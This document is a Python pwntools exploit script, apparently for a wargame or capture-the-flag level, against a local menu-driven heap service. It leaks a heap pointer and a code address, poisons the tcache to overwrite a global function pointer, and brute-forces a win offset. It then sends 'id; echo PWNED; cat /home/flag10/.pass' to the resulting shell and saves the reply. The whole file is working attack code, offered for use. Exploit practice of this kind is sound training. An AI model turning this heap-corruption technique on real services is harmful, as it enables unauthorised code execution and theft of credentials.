#!/usr/bin/env python3
# wintermute win-finder: arbitrary write to &G via tcache poison, brute win via merge-shell oracle
import sys, time
from pwn import *
context.log_level='error'
HOST,PORT='127.0.0.1',4245
OFF_HANDLER=0x1389
OFF_G=0x4040

def leak():
    io=remote(HOST,PORT)
    io.recvuntil(b'> '); io.sendline(b'1'); io.recvuntil(b'slot: '); io.sendline(b'0')
    io.recvuntil(b'> '); io.sendline(b'4'); io.recvuntil(b'slot: '); io.sendline(b'0')
    io.recvuntil(b'trace: '); h=u64(io.recv(8).ljust(8,b'\x00'))
    io.sendline(b'2'); io.recvuntil(b'slot: '); io.sendline(b'0')  # sever0
    io.recvuntil(b'> '); io.sendline(b'4'); io.recvuntil(b'slot: '); io.sendline(b'0')
    io.recvuntil(b'trace: '); page=u64(io.recv(8).ljust(8,b'\x00'))
    io.close()
    return h,page

def try_win(win, base, page, gaddr):
    try:
        io=remote(HOST,PORT); io.recvuntil(b'> ')
    except: return False
    def sp(i): io.sendline(b'1'); io.recvuntil(b'slot: '); io.sendline(str(i).encode()); io.recvuntil(b'> ')
    def sv(i): io.sendline(b'2'); io.recvuntil(b'slot: '); io.sendline(str(i).encode()); io.recvuntil(b'> ')
    def ins(i,d): io.sendline(b'3'); io.recvuntil(b'slot: '); io.sendline(str(i).encode()); io.recvuntil(b'len: '); io.sendline(str(len(d)).encode()); io.recvuntil(b'data: '); io.send(d); io.recvuntil(b'> ')
    try:
        sp(0); sp(1); sv(0); sv(1)
        ins(1, p64(page ^ gaddr))      # B.fd -> &G
        sp(2); sp(3)                    # spawn2=B, spawn3=&G
        ins(3, p64(win))                # G = win
        io.sendline(b'5')               # merge -> G()
        time.sleep(0.25)
        io.sendline(b'id; echo PWNED; cat /home/flag10/.pass')
        r=io.recv(timeout=1.5)
        if b'uid=' in r or b'PWNED' in r:
            open('/home/level10/FLAG10.txt','wb').write(r)
            io.close(); return r
        io.close(); return False
    except EOFError:
        io.close(); return False
    except Exception:
        try: io.close()
        except: pass
        return False

if __name__=='__main__':
    h,page=leak()
    base=h-OFF_HANDLER; gaddr=base+OFF_G
    print("handler=%#x base=%#x &G=%#x page=%#x"%(h,base,gaddr,page),flush=True)
    lo=int(sys.argv[1],0); hi=int(sys.argv[2],0)
    for off in range(lo,hi):
        win=base+off
        res=try_win(win, base, page, gaddr)
        if res:
            print("[WIN] off_win=%#x win=%#x"%(off,win),flush=True)
            print("RESP:", res.decode('latin1','replace'),flush=True)
            break
        if (off&0x3f)==0: print("... off=%#x"%off,flush=True)
    print("[scan done]",flush=True)
